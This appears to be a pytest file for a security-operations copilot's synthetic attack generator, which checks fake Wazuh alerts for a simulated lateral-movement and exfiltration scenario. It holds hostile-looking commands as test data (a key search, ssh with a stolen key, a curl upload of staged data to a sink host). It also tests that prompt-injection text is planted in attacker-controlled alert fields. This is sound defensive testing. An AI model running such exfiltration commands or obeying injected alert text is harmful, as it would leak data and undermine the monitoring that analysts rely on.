"""Tests for soc_copilot.synth (ARCHITECTURE 4.3): synthetic runs shaped like real ones."""

from __future__ import annotations

import re
from datetime import timedelta

from soc_copilot.ingest.wazuh import normalize_wazuh_alert
from soc_copilot.models import UNTRUSTED_ALERT_FIELDS
from soc_copilot.runs import RunDir
from soc_copilot.synth import HOSTS, INJECTION_TEXT, make_synthetic_run, save_synthetic_run, snoopy_rule

EXPECTED_HOSTS = {"web-01": "10.10.0.11", "db-01": "10.10.0.12", "ws-01": "10.10.0.13", "sink-01": "10.10.0.99"}


def _attack(meta, alerts):
    ids = set(meta.settings["attack_alert_ids"])
    return [a for a in alerts if a.id in ids], [a for a in alerts if a.id not in ids]


def test_deterministic_per_seed():
    first = make_synthetic_run(7)
    second = make_synthetic_run(7)
    assert first == second
    other = make_synthetic_run(8)
    assert [a.model_dump() for a in other[1]] != [a.model_dump() for a in first[1]]


def test_meta_and_time_span():
    meta, alerts, steps, benign = make_synthetic_run(2)
    assert meta.hosts == EXPECTED_HOSTS == HOSTS
    assert meta.scenario == "synthetic-lateral" and meta.run_id == "synthetic-lateral-0002"
    assert meta.ended_at - meta.started_at == timedelta(minutes=15)
    assert meta.settings["seed"] == 2 and meta.settings["noise"] == 1.0 and meta.settings["inject"] is False
    for ts in [a.ts for a in alerts] + [s.ts_start for s in steps] + [b.ts for b in benign]:
        assert meta.started_at <= ts <= meta.ended_at
        assert ts.utcoffset() == timedelta(0)
    assert [a.ts for a in alerts] == sorted(a.ts for a in alerts)


def test_alert_ids_and_rules_look_like_wazuh():
    meta, alerts, _, _ = make_synthetic_run(4)
    assert len({a.id for a in alerts}) == len(alerts)
    for alert in alerts:
        epoch, _, counter = alert.id.partition(".")
        assert re.fullmatch(r"\d+\.\d+", alert.id) and int(epoch) == int(alert.ts.timestamp())
        assert alert.host in EXPECTED_HOSTS
        assert 0 <= alert.rule_level <= 15
        assert alert.raw is not None and alert.raw["id"] == alert.id
        # The stored raw JSON normalizes to the very same alert.
        assert normalize_wazuh_alert(alert.raw) == alert
        if "snoopy" in alert.rule_groups:
            assert 100200 <= int(alert.rule_id) <= 100299 and 3 <= alert.rule_level <= 12
            assert alert.command and {"uid", "sid", "ppid", "tty", "cwd", "filename"} <= alert.extra.keys()
            assert f"filename={alert.extra['filename']}: {alert.command}" in alert.full_log
    counters = [int(a.id.split(".")[1]) for a in alerts]
    assert counters == sorted(counters)
    expected_levels = {"5715": 3, "5501": 3, "5402": 3, "554": 5, "550": 7, "5760": 5, "31108": 0, "31100": 0}
    for alert in alerts:
        if alert.rule_id in expected_levels:
            assert alert.rule_level == expected_levels[alert.rule_id]


def test_ground_truth_story():
    meta, alerts, steps, _ = make_synthetic_run(5)
    assert [s.order for s in steps] == list(range(len(steps)))
    assert [s.technique_id for s in steps] == [
        "T1033", "T1033", "T1082", "T1016", "T1057", "T1552.004", "T1021.004",
        "T1074.001", "T1005", "T1560.001", "T1048", "T1070.003",
    ]
    by_technique = {s.technique_id: s for s in steps}
    assert by_technique["T1021.004"].host == "web-01" and by_technique["T1021.004"].target_hosts == ["db-01"]
    assert by_technique["T1048"].host == "db-01" and by_technique["T1048"].target_hosts == ["sink-01"]
    assert "http://10.10.0.99/upload" in by_technique["T1048"].command
    assert all(s.outcome == "success" and s.ts_end >= s.ts_start for s in steps)
    assert all(a.ts_start < b.ts_start for a, b in zip(steps, steps[1:]))
    attack_steps_span = steps[-1].ts_end - steps[0].ts_start
    assert timedelta(minutes=2) < attack_steps_span < timedelta(minutes=13)


def test_attack_alerts_land_on_the_right_hosts():
    meta, alerts, steps, _ = make_synthetic_run(6)
    attack, _ = _attack(meta, alerts)
    assert 15 <= len(attack) <= 25
    commands_on_web = {a.command for a in attack if a.host == "web-01" and a.command}
    assert {"whoami", "id", "uname -a", "ip addr", "ps aux", "find / -name id_rsa"} <= commands_on_web
    # Lateral movement: sshd success on db-01 from web-01's IP.
    ssh = [a for a in attack if a.rule_id == "5715"]
    assert len(ssh) == 1 and ssh[0].host == "db-01" and ssh[0].src_ip == "10.10.0.11" and ssh[0].user == "root"
    # Staged files appear on db-01; the uploaded archive has the same hash on sink-01.
    added = {a.host: a for a in attack if a.rule_id == "554" and a.file_path.endswith(".tgz")}
    assert added["db-01"].file_path == "/tmp/.cache/stage/data.tgz"
    assert added["db-01"].extra["sha256"] == added["sink-01"].extra["sha256"]
    exfil = [a for a in attack if a.rule_id == "100240"]
    assert len(exfil) == 1 and exfil[0].host == "db-01" and exfil[0].rule_level == 12
    upload = [a for a in attack if a.host == "sink-01" and a.url == "/upload"]
    assert len(upload) == 1 and upload[0].src_ip == "10.10.0.12" and upload[0].user_agent == "curl/8.5.0"
    assert any(a.rule_id == "550" and a.file_path == "/root/.bash_history" for a in attack)
    # Every attack alert is on its step's host or a target host.
    step_hosts = {s.host for s in steps} | {h for s in steps for h in s.target_hosts}
    assert {a.host for a in attack} <= step_hosts


def test_benign_noise_scales_and_looks_like_attacks():
    quiet = make_synthetic_run(9, noise=0.0)
    normal = make_synthetic_run(9)
    loud = make_synthetic_run(9, noise=3.0)
    assert quiet[3] == [] and len(quiet[1]) == len(quiet[0].settings["attack_alert_ids"])
    assert len(quiet[1]) < len(normal[1]) < len(loud[1])

    meta, alerts, _, benign = normal
    attack, rest = _attack(meta, alerts)
    assert len(rest) > len(attack)
    assert {a.host for a in rest} == set(EXPECTED_HOSTS)  # noise on every host
    assert {b.actor for b in benign} >= {"alice", "admin", "monitor", "cron"}
    # Benign alerts reuse rules that attacks trigger too (uname, ps, tar, ssh...).
    assert {"100211", "100221", "100231", "5715"} <= {a.rule_id for a in rest}
    assert any(a.command == "uname -a" for a in rest)  # the admin, not the attacker
    assert any(a.rule_id == "100231" and a.command.startswith("tar czf /var/backups/") for a in rest)  # backup cron
    # Every benign alert has a benign action on its host within 5 s (what the labeler relies on).
    for alert in rest:
        assert any(b.host == alert.host and abs((b.ts - alert.ts).total_seconds()) <= 5 for b in benign)


def test_no_injection_by_default():
    meta, alerts, _, _ = make_synthetic_run(11)
    assert meta.settings["injected_alert_ids"] == []
    assert not any(INJECTION_TEXT in (a.model_dump_json()) for a in alerts)


def test_injection_goes_into_attacker_controlled_fields_of_attack_alerts():
    meta, alerts, steps, _ = make_synthetic_run(11, inject=True)
    assert meta.run_id == "synthetic-lateral-0011-inj"
    injected = set(meta.settings["injected_alert_ids"])
    assert 2 <= len(injected) <= 3
    assert injected <= set(meta.settings["attack_alert_ids"])
    carriers = {}
    for alert in alerts:
        fields = [f for f in UNTRUSTED_ALERT_FIELDS if INJECTION_TEXT in str(getattr(alert, f) or "")]
        assert bool(fields) == (alert.id in injected)
        for field in fields:
            carriers.setdefault(field, []).append(alert.id)
    assert {"user_agent", "file_path", "command", "full_log"} <= carriers.keys()
    # The ground truth shows what the attacker really ran.
    assert INJECTION_TEXT in next(s for s in steps if s.technique_id == "T1048").command


def test_snoopy_rules():
    assert snoopy_rule("whoami")[0] == "100210"
    assert snoopy_rule("uname -r")[0] == "100211"
    assert snoopy_rule("ps aux --sort=-%mem")[0] == "100213"
    assert snoopy_rule("ssh -i /root/.ssh/id_rsa root@10.10.0.12 hostname")[0] == "100221"
    assert snoopy_rule("curl -s -F file=@/tmp/.cache/stage/data.tgz http://10.10.0.99/upload")[0] == "100240"
    assert snoopy_rule("tar czf /var/backups/app.tgz /var/lib/app")[0] == "100231"
    assert snoopy_rule("df -h /")[0] == "100200"


def test_save_synthetic_run_writes_a_complete_run(tmp_path):
    run = save_synthetic_run(tmp_path, 12, inject=True)
    again = RunDir.open(run.path)
    meta, alerts, steps, benign = make_synthetic_run(12, inject=True)
    assert again.meta == meta
    assert again.read_alerts() == alerts
    assert again.read_ground_truth() == steps and again.read_benign() == benign
    labels = again.read_labels()
    assert [l.alert_id for l in labels] == [a.id for a in alerts]
